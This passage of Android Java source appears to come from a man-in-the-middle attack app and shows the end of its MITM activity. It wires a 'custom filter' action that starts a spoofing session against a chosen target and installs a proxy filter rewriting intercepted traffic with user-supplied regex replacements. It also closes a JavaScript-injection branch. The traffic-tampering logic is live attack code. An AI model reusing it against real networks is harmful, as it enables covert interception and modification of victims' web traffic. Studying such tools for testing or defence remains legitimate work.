                              activity.setVisibility(View.VISIBLE);

                              Toast.makeText(MITM.this, getString(R.string.tap_again), Toast.LENGTH_LONG).show();

                            } catch (ChildManager.ChildNotStartedException e) {
                              System.errorLogging(e);
                              Toast.makeText(MITM.this, getString(R.string.child_not_started), Toast.LENGTH_LONG).show();
                            }
                          } else
                            new ErrorDialog(getString(R.string.error), getString(R.string.error_js_code), MITM.this).show();
                        }
                      }
                    ).show();
                }
              }

            }).show();
          } else{
            mCurrentActivity = null;
            setStoppedState();
          }
        }
      }, null));

    mActions.add(new Action
    (
      getString(R.string.mitm_custom),
      getString(R.string.mitm_custom_desc),
      R.drawable.ic_hex_mitm_custom,
      new OnClickListener(){
      @Override
      public void onClick(View v){
        if(!System.checkNetworking(MITM.this))
          return;

        final ProgressBar activity = (ProgressBar) v.findViewById(R.id.itemActivity);

        if(activity.getVisibility() == View.INVISIBLE){
          setStoppedState();

          new CustomFilterDialog( getString(R.string.custom_filter), MITM.this, new CustomFilterDialogListener(){
            @Override
            public void onInputEntered(final ArrayList<String> from, final ArrayList<String> to){

              if(from.isEmpty() == false && to.isEmpty() == false){
                try{
                  for(String exp : from){
                    Pattern.compile(exp);
                  }

                  mSpoofSession = new SpoofSession();
                  mSpoofSession.start(new OnSessionReadyListener(){
                    @Override
                    public void onSessionReady(){
                      System.getProxy().setFilter(new ProxyFilter(){
                        @Override
                        public String onDataReceived(String headers, String data){
                          for(int i = 0; i < from.size(); i++){
                            data = data.replaceAll(from.get(i), to.get(i));
                          }

                          return data;
                        }
                      });
                    }

                    @Override
                    public void onError(String error, int resId){
                      error = error == null ? getString(resId) : error;
                      setSpoofErrorState(error);
                    }
                  });

                  activity.setVisibility(View.VISIBLE);

                  Toast.makeText(MITM.this, getString(R.string.tap_again), Toast.LENGTH_LONG).show();

                } catch(PatternSyntaxException e){
                  new ErrorDialog(getString(R.string.error), getString(R.string.error_filter) + ": " + e.getDescription() + " .", MITM.this).show();
                } catch (ChildManager.ChildNotStartedException e) {
                  System.errorLogging(e);
                  Toast.makeText(MITM.this, getString(R.string.child_not_started), Toast.LENGTH_LONG).show();
                }
              } else
                new ErrorDialog(getString(R.string.error), getString(R.string.error_filter), MITM.this).show();
            }
          }
          ).show();
        } else
          setStoppedState();
      }
    }, null));
    refreshSessionHeader();
    if(mLog != null){
      Target target = System.getCurrentTarget();
      mLog.log("Listo. Objetivo: "
              + (target == null ? "sin objetivo" : target.toString())
              + " · " + mActions.size() + " acciones.");
    }
  }

  @Override
  protected void onResume(){
    super.onResume();
    refreshSessionHeader();
    if(mActionAdapter != null)
      mActionAdapter.notifyDataSetChanged();
  }

  @Override
  public void onBackPressed(){
    setStoppedState();
    super.onBackPressed();
    overridePendingTransition(R.anim.fadeout, R.anim.fadein);
  }
}
